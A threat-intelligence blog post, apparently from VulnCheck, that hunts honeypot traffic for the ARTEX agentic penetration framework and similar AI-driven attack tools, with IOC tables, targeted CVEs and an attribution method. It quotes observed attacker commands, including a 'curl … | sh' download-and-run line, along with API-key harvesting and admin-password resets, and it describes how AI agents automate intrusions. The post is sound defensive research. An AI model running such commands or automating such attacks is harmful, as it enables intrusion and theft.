---
title: Hunting for Agentic Offensive Frameworks in VulnCheck Canary Intelligence
source: https://www.vulncheck.com/blog/hunting-for-artex
source_host: www.vulncheck.com
clip_date: 2026-12-22T04:25:35+08:00
trace_id: c5a888ec-7d66-4580-b688-c8d63813aa70
content_hash: 19f05bafe235e75be83e89761b38f19e751d3652eb56439b12b8ae00fdfb2954
status: synced
tags: []
series: null
feed_source: VulnCheck·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 43d75244-d011-8131-8cd4-e7671bda458b
ioc:
  cves:
    - CVE-2010-0219
    - CVE-2014-7146
    - CVE-2014-8598
    - CVE-2016-20016
    - CVE-2017-9841
    - CVE-2018-10561
    - CVE-2018-10562
    - CVE-2019-17558
    - CVE-2019-9082
    - CVE-2021-22911
    - CVE-2021-3129
    - CVE-2021-41773
    - CVE-2022-26134
    - CVE-2022-47945
    - CVE-2023-1389
    - CVE-2023-48022
    - CVE-2023-6021
    - CVE-2024-29291
    - CVE-2024-31982
    - CVE-2024-32114
    - CVE-2024-36401
    - CVE-2024-44000
    - CVE-2024-4577
    - CVE-2024-53944
    - CVE-2024-57727
    - CVE-2024-6047
    - CVE-2025-22905
    - CVE-2025-29927
    - CVE-2025-3248
    - CVE-2025-52691
    - CVE-2025-55182
    - CVE-2025-59528
    - CVE-2025-68493
    - CVE-2025-7083
    - CVE-2025-71324
    - CVE-2025-8943
    - CVE-2026-0768
    - CVE-2026-0769
    - CVE-2026-120468
    - CVE-2026-122051
    - CVE-2026-128867
    - CVE-2026-136535
    - CVE-2026-136536
    - CVE-2026-138294
    - CVE-2026-142596
    - CVE-2026-142748
    - CVE-2026-145672
    - CVE-2026-25895
    - CVE-2026-26216
    - CVE-2026-34197
    - CVE-2026-37004
    - CVE-2026-4020
    - CVE-2026-40281
    - CVE-2026-5027
    - CVE-2026-53753
    - CVE-2026-58455
    - CVE-2026-63030
    - CVE-2026-74233
    - CVE-2026-7873
    - CVE-2026-89026
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

There have been many recent reports about ARTEX, an open-source, AI-driven autonomous penetration testing framework, being used in automated attacks. That prompted us to look at what activity we might be seeing in VulnCheck Canaries. But before we go there, here is some background on ARTEX.

## ARTEX in the Wild

ARTEX is an open-source, multi-agent LLM penetration testing framework that works with any AI model. [The framework was built by two Chinese engineers and shortly after close-sourced by ThreatBook](https://nosian.substack.com/p/who-owns-a-hacking-harness). Several confirmed incidents and government advisories now show it being used in real attacks.

### A Handful of Confirmed Incidents

-   DIVD (September): The Dutch Institute for Vulnerability Disclosure was breached through two zero-days in Zammad. DIVD's [detailed analysis](https://www.divd.nl/hacked/) describes an incredibly noisy attacker: "In the roughly 26 hours the attacker was inside, 990 self-written scripts were produced, where a human attacker would need a few dozen at most."
-   ConnectWise (disclosed in October): [Microsoft attributed](https://www.microsoft.com/en-us/security/blog/2026/10/21/storm-0940-uses-artex-agentic-ai-connectwise-supply-chain-compromise/) the supply chain compromise to Storm-0940, a China-state aligned actor that used ARTEX to automate attacks against hundreds of organizations across many industries. After gaining access to ConnectWise Cloud Backup, the actor used ARTEX to attempt sign-ins to more than 2,250 tenants. OAuth abuse is standard for Storm-0940, but ARTEX pushed it to machine speed.
-   South Korean financial institutions: The FBI reports financially motivated attacks that exfiltrated personal information from approximately 67,000 individuals.

### Government Response

[CISA's alert](https://www.cisa.gov/news-events/alerts/2026/11/30/defending-against-malicious-use-agentic-offensive-frameworks) lists ARTEX alongside Cairn, PentAGI, HexStrike, and Cyber Strike AI as agentic offensive frameworks that increase the speed and scale of intrusions. The FBI's [Flash Threat Overview](https://www.ic3.gov/CSA/2026/261113.pdf) adds two points: some intrusions went from initial targeting to privileged access in under three hours, and the framework lets actors with minimal technical expertise run complex, multi-target operations.

## Hunting for ARTEX in VulnCheck Canaries

For this hunt, I turned to [ThreatDefence's Agentic Attack Detections](https://github.com/ThreatDefence/agentic-attack-detections), which provides open-source detection rules, hunting queries and indicators for agentic attack frameworks including ARTEX. Because it covers 85 frameworks, it should also surface other agentic offensive frameworks (AOFs) being used. After our initial run, we expanded the detections using [Huntress's insights into the ARTEX intrusions they've seen](https://www.huntress.com/blog/detecting-artex-intrusions), and with markers we found in the canary traffic itself.

We reviewed 5.8M Canary records between 2025-10-16 and 2026-12-15 to understand when we first saw indications of ARTEX and other agentic frameworks being used in attacks.

## What We Observed in Our Canaries

![Commercial Age of Vulnerability](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/082c135ca3495cae.png)

Of the 5.8M records, 7,955 matched at least one detection, with varying confidence levels. Most of those are weak signals: IPs that also host an exposed framework console, generic strings, or IP-list matches. Only **414 records from 58 IPs** carry evidence in the traffic itself that ties them to an agentic framework, and almost all of that is ARTEX.

Here's how the 7,955 detections narrow to 414:

| Step | Records |
| --- | --- |
| All detections | 7,955 |
| Lead (no attribution): IPs hosting a framework console, or lookalike/self-named tools, with no framework markers in the traffic | −4,142 |
| Low: generic strings and self-labeled tools | −2,697 |
| IOC IP match: source IP on a public IOC list, no markers in the traffic | −535 |
| High (400) and Medium (181)\* | 581 |
| C2 and tunnel infrastructure matches (AdaptixC2, FRP) | −123 |
| The same record matched by more than one detection | −44 |
| **Records with framework evidence in the traffic** | **414 (58 IPs)** |

\*High records name the tool: artex-i run IDs, artx nonces, ARTEX_MARK,.artex_id. Medium records match ARTEX's style without naming it: intent-ID job names such as ul-i2976-p1, and markers such as VFY19\_ and JOB_END\_ .

Here are the 7,955 agentic framework detections by month, colored by how confident we are in the attribution:

![Commercial Age of Vulnerability](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d25a6c5fca38a448.png)

Taken at face value, detections start in late 2025 and peak in August 2026. But confidence in the attribution varies widely. Nearly all the earlier activity is gray: IPs that later hosted an agentic framework console, with nothing in the traffic tying it to that framework. The August peak is two hosting boxes at one provider (TECHOFF SRV), now running ARTEX and AntiFox consoles. The January bar is two IPs now running PentAGI consoles. All four consoles were seen on Shodan in November 2026, long after that traffic. That looks more like repurposed infrastructure, or existing threat actors adding agentic tooling, than early framework attacks.

The high-confidence detections tell a different story. They appear in October and grow quickly: confirmed ARTEX came from 2 IPs in October, 8 in November and 28 in the first half of December. Agentic frameworks are new to our canaries, but they're on the rise.

### What Tools Did We See and How Often?

| Framework | Evidence in the traffic | Records | IPs | First Seen | Last Seen |
| --- | --- | --- | --- | --- | --- |
| ARTEX (confirmed) | Tool name or ARTEX-specific markers: `artex-i28722` user agents, `ARTX19835_OK` and `ARTEX_MARK` nonces, `/app/.artex_id`, `ArtexFleet-Recon/1.0` | 385 | 36  | 2026-10-29 | 2026-12-15 |
| ARTEX (intent IDs) | Huntress/Wiz-style `<word>-i<digits>` job names, such as `ul-i2976-p1` and `tr-i3110-canary-0001`, in Ray and MLflow jobs | 22  | 20  | 2026-11-23 | 2026-12-10 |
| Possible ARTEX | A rare `VFY19_` marker shared with one confirmed ARTEX IP (see Attribution) | 10  | 1   | 2026-12-15 | 2026-12-15 |
| AIScan | `aiscan` user agent (`ai-mass-rce/2.0`) against Flowise and Ray | 6   | 1   | 2026-06-13 | 2026-06-13 |
| APEX | `APEX` user agent against Struts | 3   | 1   | 2026-11-27 | 2026-11-27 |

Some tools show up only as a lead:

-   **PentAGI, Cairn and CLPZ:** the only matches are source IPs on published IOC lists, with no framework markers in the traffic.
-   **Lookalike names:** `BRTEX/2.0` (23 records) and `stryx-verify/1.0` (9).
-   **Self-named "agent" tools:** `Aegis-RT`, `Livepyre-agent`, `tg-agent-rt`.

We found nothing from CyberStrikeAI, VShell, Pentest Harness or the ARTEX-Ultra fork's markers in this dataset.

ARTEX activity is bursty. After a handful of records in late October and November, one day accounts for most of it: on December 7, a group of AWS and Alibaba hosts in Hong Kong sent 243 records, mostly against Rocket.Chat and MantisBT. December closed with a router wave on the 15th: three IPs hitting Edimax `/goform/mp` with `echo ARTEX_MARK_134`.

### What Technologies Are Being Targeting?

| Target | Confirmed ARTEX records |
| --- | --- |
| Rocket.Chat (CVE-2021-22911) | 160 |
| MantisBT (CVE-2014-8598, CVE-2014-7146) | 74  |
| Ray (CVE-2023-48022, CVE-2023-6021, CVE-2026-138294) | 44  |
| GeoServer (CVE-2024-36401) | 27  |
| Edimax routers (CVE-2025-22905, CVE-2026-122051, CVE-2025-7083) | 20  |
| Langflow (CVE-2025-3248, CVE-2026-0768) | 19  |
| Apache Solr (CVE-2019-17558) | 17  |
| LiteLLM (CVE-2026-37004, CVE-2026-136536) | 7   |
| Tomcat, Dify, ActiveMQ, Flowise, LibreNMS, WordPress plugin | 2–4 each |

Two patterns stand out:

-   **Old bugs dominate the volume.** Rocket.Chat and MantisBT make up 60% of it, mostly from the December 7 burst.
-   **AI platforms are a steady target.** Ray, Langflow, LiteLLM, Dify and Flowise (about 75 records) show up again and again. People stand up these platforms quickly to build AI workflows, and they often end up internet-facing with code execution built in. The Ray jobs went further than a vulnerability check: several harvested LLM API keys and checked for GPUs (`nvidia-smi -L || echo NO_NVSMI`).

Two WordPress hits (156.243.226.127 and 13.208.246.26, December 14) reset the site admin's password to `Artx#2026wp` demonstrating account takeover capabilities.

### IP IOCs

These 36 source IPs carry ARTEX markers in their traffic. **None of them appear in any public IOC list we checked**, including the ThreatDefence indicators, its ARTEX proxy pool and the FBI PSA.

| IP  | ASN | Country | Records | Seen | Targets | Marker |
| --- | --- | --- | --- | --- | --- | --- |
| 193.29.139.210 | Greenhost | NL  | 2   | 2026-10-29 | ActiveMQ | `ARTX19835_OK` |
| 5.83.129.90 | TAKEHOST | DE  | 9   | 10-31 – 11-17 | GeoServer, Langflow | `artex-i28722` |
| 5.83.129.153 | TAKEHOST | DE  | 14  | 11-04 – 11-17 | GeoServer, Langflow | `artex-i28722` |
| 156.146.38.167 | Datacamp | US  | 8   | 11-04 | GeoServer | `artex-i29391` |
| 103.125.233.55 | xTom | HK  | 2   | 11-07 | Flowise | `zzz-nonexistent` probe path |
| 130.12.6.88 | Hostious | US  | 1   | 11-24 | Ray | `ScopeWeaver` (renamed ARTEX) |
| 68.115.218.87 | Charter | US  | 4   | 11-25 | Langflow | `ARTX18951` |
| 144.31.221.127 | Kyonix | DE  | 5   | 11-26 – 12-07 | Langflow, LiteLLM | `(compatible; artx-security)` |
| 66.42.81.86 | Vultr | US  | 5   | 11-26 | LiteLLM | `.artex_id` |
| 107.175.209.73 | HostPapa | US  | 1   | 12-02 | Langflow | `ArtexProbe` |
| 210.0.244.5 | HGC | HK  | 4   | 12-06 | Ray | `artex` |
| 154.64.246.87 | NetLab Global | HK  | 5   | 12-06 | Ray | `artex` |
| 18.162.45.98 | AWS | HK  | 40  | 12-07 – 12-08 | MantisBT, Tomcat, LibreNMS | `artx` nonces |
| 18.166.15.165 | AWS | HK  | 2   | 12-07 | Tomcat | `artx` |
| 43.198.207.208 | AWS | HK  | 117 | 12-07 | Rocket.Chat, MantisBT | `artx` nonces |
| 8.218.73.74 | Alibaba | HK  | 2   | 12-07 – 12-08 | Django, LibreNMS | `artx` |
| 43.198.88.220 | AWS | HK  | 80  | 12-07 | Rocket.Chat | `artx` nonces |
| 192.42.116.64 | Tor exit | NL  | 1   | 12-07 | Langflow | `artx-i67591` |
| 171.25.193.79 | Tor exit | SE  | 1   | 12-07 | Langflow | `artx-i67591` |
| 5.255.125.94 | The Infrastructure Group | NL  | 4   | 12-08 | Langflow | `ARTEXVRFY19_` |
| 191.217.210.48 | —   | GB  | 30  | 12-10 | Ray | `artx` |
| 168.144.161.93 | DigitalOcean | AU  | 1   | 12-10 | Ray | `artx` |
| 103.31.210.168 | Microlink | SG  | 1   | 12-10 | Ray | `artex-i10046` |
| 147.90.205.97 | —   | US  | 13  | 12-11 – 12-12 | Solr | `ARTEX_MARK` |
| 107.170.5.164 | DigitalOcean | US  | 3   | 12-11 – 12-12 | Solr | `ARTEX_MARK` |
| 167.99.154.239 | DigitalOcean | US  | 1   | 12-11 | Solr | `ARTEX_MARK` |
| 69.33.88.36 | Cogent | US  | 1   | 12-11 | Langflow | `ARTX3248` |
| 13.143.63.250 | Ace Data Centers | US  | 2   | 12-11 | Ray | `N_ARTX` job + GPU check |
| 172.69.48.218, 104.23.243.212, 104.22.24.146 | Cloudflare (egress) | US  | 3   | 12-13 | Dify | `ArtexFleet-Recon/1.0` |
| 156.243.226.127 | IT Hostline | HK  | 2   | 12-14 | WordPress, CodeIgniter | `Artx#2026wp` password reset |
| 13.208.246.26 | AWS | JP  | 1   | 12-14 | WordPress | `Artx#2026wp` password reset |
| 64.188.91.99 | H2Nexus | DE  | 9   | 12-15 | Edimax routers | `ARTEX_MARK_134` |
| 51.17.164.127 | AWS | IL  | 8   | 12-15 | Edimax routers | `ARTEX_MARK_134` |
| 77.239.124.140 | Banatsync | NL  | 3   | 12-15 | Edimax routers | `ARTEX_MARK_134` |

The infrastructure shifts over time: small VPS providers through November, then cloud hosts in Hong Kong on December 7, then Tor exits, Cloudflare egress and residential addresses in December.

Other frameworks with markers in their traffic:

| IP  | ASN | Framework | Records | Targets |
| --- | --- | --- | --- | --- |
| 23.234.105.96 | tzulo | AIScan | 6   | Flowise CVE-2025-59528, Ray CVE-2023-48022 |
| 62.101.165.81 | Keminet | APEX | 3   | Struts CVE-2025-68493 |
| 103.190.214.174 | Lintasarta | Possible ARTEX | 10  | Langflow CVE-2026-128867 |

### IPs Hosting Agentic Framework Consoles Attacking

ThreatDefence also tracks agentic framework consoles exposed on the internet. These 32 IPs host one of those consoles (per Shodan) and also attacked our canaries, sending 4,029 records between them. Half of the 32 (16 IPs, 3,535 records) host an ARTEX console. None of their traffic carries framework markers. It looks like ordinary scanning: generic browser and Googlebot user agents, `python-requests`, and a narrow set of CVEs.

That's the attribution problem in a nutshell. The ARTEX traffic we can confirm names itself, through user agents, nonces and marker files that the operator left in place. When an operator drives ordinary tooling or strips those markers, ARTEX traffic looks like everyone else's, and nothing in the request ties it back. These console hosts may be that gap. They may also be existing attacker infrastructure that added ARTEX later: some were hitting our canaries in December 2025, ten months before ARTEX was first reported. The 385 confirmed records are a floor, not a full count.

| IP  | Hosting | Console | Records | Top CVEs targeted | Seen in canaries |
| --- | --- | --- | --- | --- | --- |
| 93.123.109.163 | TECHOFF SRV | ARTEX | 1,556 | CVE-2026-63030, CVE-2025-55182, CVE-2024-44000 | 2026-07-08 – 2026-12-03 |
| 45.148.10.183 | TECHOFF SRV | ARTEX | 1,201 | CVE-2024-29291, CVE-2024-44000, CVE-2026-0768 | 2026-08-10 – 2026-11-06 |
| 93.152.214.168 | Euro Crypt EOOD | ARTEX | 233 | CVE-2026-40281, CVE-2026-89026, CVE-2025-8943 | 2026-11-10 – 2026-11-27 |
| 139.99.124.59 | OVH | PentAGI | 220 | CVE-2017-9841, CVE-2024-4577, CVE-2021-41773 | 2026-01-29 – 2026-01-30 |
| 185.177.72.50 | Bucklog | ARTEX | 149 | CVE-2026-4020, CVE-2024-29291, CVE-2024-44000 | 2026-10-17 – 2026-10-18 |
| 45.138.12.32 | —   | ARTEX | 141 | CVE-2026-120468 | 2026-11-27 – 2026-12-05 |
| 176.65.149.95 | Pfcloud | ARTEX | 114 | CVE-2025-3248, CVE-2026-7873, CVE-2026-0769 | 2026-11-17 |
| 195.178.110.223 | TECHOFF SRV | PentAGI | 65  | CVE-2026-63030, CVE-2017-9841, CVE-2021-3129 | 2026-08-03 – 2026-11-29 |
| 161.97.178.84 | Contabo | Hermes Agent | 62  | CVE-2025-8943, CVE-2025-71324 | 2026-11-01 – 2026-11-15 |
| 186.240.199.69 | IENS Technology | ARTEX | 51  | CVE-2026-142748, CVE-2026-138294 | 2026-12-09 |
| 91.224.92.14 | Host Baltic | PentAGI | 47  | CVE-2024-53944, CVE-2025-55182, CVE-2024-6047 | 2025-12-30 – 2026-01-26 |
| 167.17.69.200 | GTHost | CyberStrikeAI | 32  | CVE-2026-145672, CVE-2026-136535 | 2026-12-13 – 2026-12-14 |
| 150.241.83.103 | Serv.Host | Hermes Agent | 16  | CVE-2024-57727, CVE-2022-47945, CVE-2010-0219 | 2026-11-11 – 2026-12-13 |
| 176.65.132.17 | TechTies | ARTEX | 15  | CVE-2023-1389 | 2025-12-15 – 2025-12-16 |
| 176.65.132.53 | TechTies | ARTEX | 15  | CVE-2025-55182 | 2026-08-01 |
| 2.57.122.207 | Unmanaged Ltd | ARTEX | 15  | CVE-2026-25895, CVE-2026-26216, CVE-2026-53753 | 2026-11-20 – 2026-12-03 |
| 23.226.135.117 | HostPapa | PentAGI | 15  | CVE-2025-8943, CVE-2024-31982 | 2025-12-15 – 2026-01-31 |
| 98.159.102.18 | —   | ARTEX | 13  | CVE-2019-9082 | 2026-11-28 |
| 23.226.70.138 | Input Output Flood | ARTEX | 12  | CVE-2025-3248, CVE-2026-0768 | 2026-10-30 – 2026-11-01 |
| 108.62.161.51 | Leaseweb USA | ARTEX | 10  | CVE-2026-58455 | 2026-10-21 |
| 119.27.186.117 | Tencent | CyberStrikeAI | 7   | CVE-2026-34197, CVE-2024-32114 | 2026-04-24 |
| 194.14.217.65 | M247 | ARTEX | 7   | CVE-2026-0769 | 2026-12-01 |
| 194.233.80.219 | Contabo | HexStrike | 7   | CVE-2025-55182, CVE-2026-142596, CVE-2025-29927 | 2026-12-09 – 2026-12-10 |
| 195.26.246.148 | Contabo | Hermes Agent | 6   | CVE-2026-0768 | 2026-10-26 – 2026-10-31 |
| 114.242.25.133 | China Unicom | PentAGI | 5   | CVE-2016-20016, CVE-2018-10562, CVE-2018-10561 | 2026-06-08 – 2026-08-29 |
| 38.45.72.90 | Cogent | PentAGI | 4   | CVE-2025-3248, CVE-2025-52691 | 2026-11-22 |
| 62.212.70.108 | Leaseweb | Agent Zero | 4   | CVE-2024-36401, CVE-2022-26134, CVE-2026-0769 | 2026-06-21 – 2026-06-28 |
| 103.39.108.200 | Cloudie | ARTEX | 2   | CVE-2025-3248 | 2026-11-05 |
| 150.109.198.102 | Tencent | Hermes Agent | 2   | CVE-2021-41773 | 2026-06-18 – 2026-06-19 |
| 139.162.50.186 | Akamai (Linode) | ARTEX | 1   | CVE-2026-5027 | 2026-06-27 |
| 167.99.0.98 | DigitalOcean | Strix | 1   | CVE-2026-74233 | 2026-12-11 |
| 219.133.7.140 | China Telecom | Agent Zero | 1   | CVE-2025-3248 | 2026-11-22 |

Three of the top eight sit in the same provider (TECHOFF SRV, AS48090) and account for about 2,800 records between them.

## Attribution to Agentic Offensive Frameworks

Not every attribution here is equally strong. What separates them is where the evidence sits: in the traffic itself, in tradecraft shared with known activity, or only in a list someone else published. Here's one example at each level.

### Strong: the tool names itself

On November 4, 2026, two TAKEHOST IPs in Germany, 5.83.129.153 and 5.83.129.90, sent 17 GeoServer exploits (CVE-2024-36401) with this user agent:

```md
Mozilla/5.0 (X11; Linux x86_64) artex-i28722
```

That's the tool's name plus a run ID in the `<word>-i<digits>` format Huntress and Wiz describe for ARTEX intent IDs. The same day, 156.146.38.167 (Datacamp, US) hit the same GeoServer bug as `artex-i29391`, a second run of the same tool.

The payloads carry the name too, even when the user agent doesn't. On October 31, 5.83.129.90 sent a GeoServer exploit under a plain browser user agent. It ran a base64-encoded bash loop that logged its work to `/tmp/artx_created_$N`, then came back to read the result from `/geoserver/www/artx6isgnfcgl6.txt`. On November 17, 5.83.129.153 sent a Langflow exploit (CVE-2026-0768) that ran `echo artx611028q8o042j0fqt|md5sum; id; hostname`.

The tool name shows up in the user agent, in file names written on the target, and in the command nonces, across the same small group of hosts over three weeks. That's as close to attribution as network traffic gets. A user agent can be copied, but nobody has a reason to fake ARTEX's run IDs and file-naming at the same time, and the exploit-then-read-back rhythm matches how ARTEX works.

### Moderate: shared tradecraft, no name

On December 15, 2026, 103.190.214.174 (Lintasarta, Indonesia) spent about 25 minutes on a Langflow canary (CVE-2026-128867). It registered accounts, logged in, and built flows named `zz_rce_<hex>` that ran:

```md
echo VFY19_bafb3696e6d7; id; hostname
```

It then dumped Langflow's stored variables, which is where Langflow keeps API keys.

Nothing in the traffic says ARTEX. But across 5.8 million canary records, the `VFY19_` marker shows up on exactly one other IP: 5.255.125.94 (Netherlands), which hit Langflow on December 8 with `echo ARTEXVRFY19_B_<timestamp>`, naming itself outright. The `zz` naming also matches the job and file names Huntress documented in ARTEX intrusions.

We label this "possible ARTEX" and keep it out of the confirmed counts. The marker is rare and the target is the same, but the format differs slightly, the user agent differs, and a shared verification string could come from shared code rather than the same tool.

### Weak: an IP on someone else's list

IP attribution is weak on its own, because infrastructure gets reused. 23.226.135.117 (HostPapa/ColoCrossing, US) is in ThreatDefence's [PentAGI indicators](https://github.com/ThreatDefence/agentic-attack-detections/blob/e442c326c34e39e79a8e9d7ac1d089be1b9694ac/frameworks/pentagi/sentinel/hunting/01-indicator-sweep.kql#L11), sourced from RST Cloud. The listing says the IP hosts an exposed PentAGI console (renamed "xhackai", port 8443, first seen November 2, 2026), rates it low confidence, and notes that "an exposed console is not proof of malicious use."

Our canaries saw this IP 15 times, from December 15, 2025 to January 31, 2026, almost a year before that sighting:

-   An XWiki Groovy-injection check (CVE-2024-31982) that ran `id` and returned the output in an error message.
-   A Flowise exploit (CVE-2025-8943) that downloaded and ran a script from the attacker's own server: `curl … http://23.226.135.117:6554/slt | sh`.

That looks like commodity botnet activity, not an AI agent. It could be an operator who later moved to agentic tooling, or a cheap VPS address that was passed to a new tenant.

The same caution applies to government lists. 34.156.218.56, which the FBI lists for ARTEX-style activity (PSA I-120526-PSA), sent 21 records between November 25 and December 2. All of them were generic `.env` and debug-log probes (CVE-2024-44000, CVE-2024-29291), with no ARTEX markers in any of them.

| Level | Basis | Example | How we report it |
| --- | --- | --- | --- |
| Strong | Framework name or ARTEX-specific markers in the traffic | 5.83.129.153 `artex-i28722` | Confirmed (385 records, 36 IPs) |
| Moderate | Rare marker or tradecraft shared only with confirmed activity | 103.190.214.174 `VFY19_` | Possible, listed separately |
| Weak | Source IP appears on an IOC or exposed-console list | 23.226.135.117 (PentAGI console) | Lead only, not counted |

### Directly attributing agentic offensive frameworks is hard

1.  **The framework usually drives existing offensive tools.** In a careful configuration, the AOF itself never shows up in an attack. Everything we confirmed came from operators who left ARTEX's defaults in place: run IDs in user agents, `artx` nonces, `ARTEX_MARK` echoes.
2.  **We can't easily tell adoption from attention.** Because of that, it's hard to say whether AOFs are being used broadly or we're just hearing about them more because it's a new AI tool/tactic.
3.  **We are likely seeing the start of adoption.** The confirmed activity runs from October 29 to December 15, 2026, and the number of distinct hosts and marker styles grows through December. AOF use looks to be moving past the experimental phase. The recent rise in incident reports appear to support this theory.

## Why Is Attribution Volume So Low?

Between ARTEX's first appearance in the canaries (October 29) and the end of the dataset, confirmed ARTEX traffic is **385 of 3,647,881 records (0.01%)** and **36 of 27,819 source IPs**.

Considerations:

1.  **ARTEX may still be experimental.** Threat actors may be using it less than the media coverage suggests or testing alternative AOF tooling but also recent incidents appear to highlight it might be being used much more aggressively than the attribution suggests.
2.  **ARTEX may be used for targeted attacks.** and less for broad scanning and exploitation, so focused intrusions like the ConnectWise and DIVD cases might not show up in our canaries.
3.  **ARTEX use isn't easy to attribute.** Our count only includes operators who left markers in place. The 32 console-host IPs (4,029 records) and the IP-list matches could hide more ARTEX activity that we can't prove.

## About VulnCheck

VulnCheck is helping organizations not just to solve the vulnerability prioritization challenge - we’re working to help equip any product manager, CSIRT/PSIRT or SecOps team and Threat Hunting team to get faster and more accurate with infinite efficiency using VulnCheck solutions.

We knew that we needed better data, faster across the board, in our industry. So that’s what we deliver to the market. We’re going to continue to deliver key insights on vulnerability management, exploitation and major trends we can extrapolate from our dataset to continuously support practitioners.

Are you interested in learning more? If so, VulnCheck's [Exploit & Vulnerability Intelligence](https://vulncheck.com/product/exploit-intelligence) has broad threat actor coverage. Register and demo our data today.
